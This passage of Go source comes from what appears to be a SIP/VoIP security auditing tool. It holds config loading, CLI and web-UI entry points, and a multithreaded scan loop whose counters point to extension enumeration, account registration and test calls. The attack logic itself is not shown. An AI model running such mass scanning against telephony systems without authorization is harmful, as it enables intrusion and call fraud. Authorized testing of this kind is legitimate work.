						for _, vuln := range vulns {
							result.Vulns = append(result.Vulns, vuln)
							atomic.AddInt64(&stats.vulnsFound, 1)
							emitSSE("vuln", fmt.Sprintf("[VULN] %s severity=%s: %s",
								vuln.VulnType, vuln.Severity, vuln.Details))
						}
					}
				}
			}
		}

		saveRegisteredSessions(result.Sessions)
		saveCallResults(result.CallResults)
		saveVulnerabilities(result.Vulns)
	}

	atomic.AddInt64(&stats.processedTargets, 1)
	return result
}

func loadConfig() Config {
	cfg := defaultConfig

	data, err := os.ReadFile("config.json")
	if err != nil {
		return cfg
	}

	_ = json.Unmarshal(data, &cfg)
	if cfg.Threads == 0 {
		cfg.Threads = 10
	}
	if cfg.Timeout == 0 {
		cfg.Timeout = 15
	}
	if cfg.Transport == "" {
		cfg.Transport = "udp"
	}
	return cfg
}

func main() {
	globalConfig = loadConfig()

	// Check for CLI mode
	if len(os.Args) > 1 {
		switch os.Args[1] {
		case "scan":
			runCLIScan()
			return
		case "web":
			port := "8899"
			if len(os.Args) > 2 {
				port = os.Args[2]
			}
			startWebUI(port)
			return
		case "version":
			fmt.Println("SipCeo V2 — SIP Security Auditor")
			fmt.Println("Version: 2.0.0")
			return
		default:
			fmt.Println("Usage: sipceo [scan|web|version]")
			fmt.Println("  scan  - Run audit from CLI using config.json")
			fmt.Println("  web   - Start WebUI (default port 8899)")
			return
		}
	}

	// Default: start WebUI
	fmt.Println("╔═══════════════════════════════════════╗")
	fmt.Println("║       SipCeo V2 — SIP Auditor        ║")
	fmt.Println("║   SIP/VoIP Security Testing Tool      ║")
	fmt.Println("╚═══════════════════════════════════════╝")
	fmt.Println()
	startWebUI("8899")
}

func runCLIScan() {
	targets, err := parseTargets(globalConfig.TargetsFile)
	if err != nil {
		log.Fatalf("Error loading targets: %v", err)
	}

	stats.totalTargets = int64(len(targets))
	fmt.Printf("[*] Loaded %d targets, mode=%s, threads=%d\n", len(targets), globalConfig.Mode, globalConfig.Threads)

	// Worker pool
	targetCh := make(chan Target, len(targets))
	var wg sync.WaitGroup

	for i := 0; i < globalConfig.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range targetCh {
				auditTarget(t)
			}
		}()
	}

	for _, t := range targets {
		targetCh <- t
	}
	close(targetCh)

	wg.Wait()

	fmt.Printf("\n[*] Scan complete!\n")
	fmt.Printf("    Extensions Found: %d\n", atomic.LoadInt64(&stats.extensionsFound))
	fmt.Printf("    Registered:       %d\n", atomic.LoadInt64(&stats.registered))
	fmt.Printf("    Calls OK:         %d\n", atomic.LoadInt64(&stats.callsSuccessful))
	fmt.Printf("    Vulnerabilities:  %d\n", atomic.LoadInt64(&stats.vulnsFound))
}

// ============================================================================
// UTILITY: used by other files
// ============================================================================

// Unused import guards
var (
	_ = filepath.Base
	_ = io.EOF
	_ = big.NewInt
	_ = bufio.NewReader
	_ = sort.Strings
	_ = math.Min
)
